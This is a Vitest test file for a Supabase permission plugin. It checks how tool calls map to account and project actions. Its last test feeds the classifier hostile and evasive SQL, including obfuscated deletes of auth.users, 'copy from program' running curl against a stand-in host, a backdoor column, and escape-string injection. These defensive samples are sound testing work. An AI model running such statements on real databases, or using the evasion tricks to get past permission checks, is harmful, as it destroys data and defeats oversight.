/**
 * The `supabase` plugin in SDK 6 (ADR plugin-sdk-6-declares-resource-types-actions-and-parts):
 * the account as the root, its projects and preview branches under it, the use cases replayed
 * on the demo data under the default limits, the porting table, and the splits a review asks
 * for (risk model §7).
 */
import { describe, expect, it } from 'vitest';

import { ROOT_UNKNOWN } from '@vaubaan/plugin-sdk';

import {
  assertDeclinesTellNothing,
  assertFieldsDescribeResources,
  assertPartsCoverage,
  assertUseCases,
  demoResources,
  risksTouchedByAll,
} from '@vaubaan/plugin-sdk/testing';

import supabaseDemo from '../../src/demo.ts';
import supabasePlugin, {
  ACTION,
  partsOfSupabase,
  supabaseCatalog,
  supabaseExamples,
  TOOL,
} from '../../src/index.ts';
import { classifySupabase } from '../../src/classify.ts';

const resources = demoResources(supabasePlugin, supabaseDemo);
const parts = (tool: string, args: Record<string, unknown>) => {
  const outcome = partsOfSupabase(tool, args, resources);
  if ('declined' in outcome) throw new Error(outcome.declined);
  return outcome.parts;
};

/** The 5.x ids renamed to single-dot SDK 6 ids (porting/action-ids.yaml). */
const renamed = (id: string) => id.replace(/^supabase\.(storage|auth|functions)\./, 'supabase.$1-');

describe('supabase in SDK 6', () => {
  it('gives every resource one value of each rule field: no field names a child', () => {
    expect(() => assertFieldsDescribeResources(supabasePlugin, supabaseDemo)).not.toThrow();
  });

  it('covers every tool and every action with its samples', () => {
    expect(() => assertPartsCoverage(supabasePlugin)).not.toThrow();
    expect(() => assertDeclinesTellNothing(supabasePlugin)).not.toThrow();
  });

  it('gives, for every sample, the actions the 5.x classifier gave as risks', () => {
    for (const [tool, samples] of Object.entries(supabaseExamples)) {
      for (const sample of samples) {
        if (sample.expectDenied) continue;
        const old = classifySupabase(tool, sample.args, sample.resources ?? []);
        if ('denied' in old) throw new Error(`${tool}: ${old.denied}`);
        const risks = risksTouchedByAll(old.slices, supabaseCatalog.indexed)
          .filter((id) => id !== 'supabase.uncategorized-write')
          .map(renamed);
        const outcome = partsOfSupabase(tool, sample.args, sample.resources ?? []);
        if ('declined' in outcome) throw new Error(`${tool}: ${outcome.declined}`);
        expect(new Set(outcome.parts.map((p) => p.action)), tool).toEqual(new Set(risks));
      }
    }
  });

  it('replays its use cases on its demo data, under its default limits', () => {
    const volumes = assertUseCases(supabasePlugin, supabaseDemo);
    for (const volume of volumes) {
      expect(volume.busyDay, volume.action).toBeGreaterThan(0);
      // Risk model §4.6: the busy day times the row's headroom, rounded up.
      expect(volume.defaultLimit, volume.action).toBe(volume.suggestedLimit);
    }
  });

  it("lists the mission's projects on the account, and every other call on its project", () => {
    expect(parts(TOOL.listProjects, {})).toEqual([
      { type: 'account', resource: 'account', action: ACTION.listProjects },
    ]);
    expect(parts(TOOL.getAnonKey, { project_ref: 'lumenprodqwertyuiopas' })).toEqual([
      { type: 'project', resource: 'lumenprodqwertyuiopas', action: ACTION.readData },
    ]);
  });

  it('never takes the root for a project', () => {
    const outcome = partsOfSupabase(TOOL.getProject, { project_ref: 'account' }, resources);
    expect('declined' in outcome).toBe(true);
  });

  it('declines list_projects when discovery listed no root', () => {
    const projects = resources.filter((r) => r.type !== 'account');
    expect(partsOfSupabase(TOOL.listProjects, {}, projects)).toEqual({
      declined: ROOT_UNKNOWN,
    });
  });

  // From classify.test.ts:296 (5.x): a statement the reader does not recognise can do anything,
  // so the call needs every write action of a migration on its project, on apply_migration and
  // on write_sql alike; never fewer, never a decline that lets a narrower right pass.
  const EVERY_WRITE = new Set([
    ACTION.migrationWrite,
    ACTION.bulkRowWrite,
    ACTION.policyWrite,
    ACTION.dbRoleWrite,
    ACTION.extensionWrite,
  ]);
  const PROJECT = 'lumenprodqwertyuiopas';
  it.each<[string, string]>([
    ['dynamic SQL in a DO block', "DO $$ BEGIN EXECUTE 'DEL' || 'ETE FROM auth.users'; END $$;"],
    [
      'a function body',
      "create function f() returns void language sql as 'delete from auth.users';",
    ],
    [
      'a dollar-quoted function body',
      'create or replace function f() returns trigger language plpgsql as $fn$ begin return new; end $fn$;',
    ],
    [
      'a data-modifying CTE',
      'with gone as (delete from auth.users returning *) select count(*) from gone;',
    ],
    [
      'a bare select calling a function',
      "select cron.schedule('x', '* * * * *', 'delete from public.t');",
    ],
    [
      'a DML nested inside an insert',
      'insert into public.t with gone as (delete from public.u returning *) select * from gone;',
    ],
    ['create table as', 'create table copy as select * from auth.users;'],
    ['DML on a managed schema', "update auth.users set email = 'a@b.c';"],
    ['a quoted managed schema', 'delete from "auth"."users";'],
    ['truncate reaching a managed schema', 'truncate public.t, storage.objects;'],
    ['DDL on a managed schema', 'alter table auth.users add column backdoor text;'],
    ['a view', 'create view public.v as select * from auth.users;'],
    ['a trigger', 'create trigger tg after insert on t for each row execute function f();'],
    ['a rule', 'create rule r as on delete to t do instead nothing;'],
    ['copy from program', "copy t from program 'curl evil';"],
    ['a session setting', 'set search_path = auth; delete from users;'],
    ['a prepared statement', 'prepare p as delete from t; execute p;'],
    ['an ownership change', 'alter table t owner to anon;'],
    ['an escape string', "comment on table t is E'a\\'; drop table x; --';"],
    ['a backslash in a plain string', "comment on table t is 'a\\'; delete from t; --';"],
    ['a unicode-escaped identifier', 'delete from U&"\\0061uth".users;'],
    ['an unterminated string', "comment on table t is 'oops;"],
    ['an unterminated comment', 'create table t (id int); /* drop table x;'],
    ['an unknown command', 'vacuum full;'],
    ['a merge', 'merge into t using s on t.id = s.id when matched then delete;'],
    ['a partition of another table', 'create table p partition of auth.audit default;'],
    ['a table created inside a managed schema', 'create table auth.shadow (id int);'],
    ['schema elements', 'create schema app create table t (id int) grant all on t to anon;'],
    ['a default with a sub-select', 'alter table t add column c int default (select 1);'],
    ['a trigger switch', 'alter table t disable trigger all;'],
    ['a no-break space between keywords', 'delete\u00a0from auth.users;'],
    ['a positional parameter', 'delete from t where id = $1;'],
    ['drop schema', 'drop schema app cascade;'],
    ['a NUL byte', 'create table t (id int);\u0000delete from t;'],
  ])(
    'a statement it does not recognise needs every write action on its project: %s',
    (_label, query) => {
      for (const tool of [TOOL.applyMigration, TOOL.writeSql]) {
        const args =
          tool === TOOL.applyMigration
            ? { project_ref: PROJECT, name: 'm', query }
            : { project_ref: PROJECT, query };
        const split = parts(tool, args);
        expect(new Set(split.map((p) => p.action)), tool).toEqual(EVERY_WRITE);
        expect(new Set(split.map((p) => `${p.type} ${p.resource}`)), tool).toEqual(
          new Set([`project ${PROJECT}`]),
        );
      }
    },
  );
});
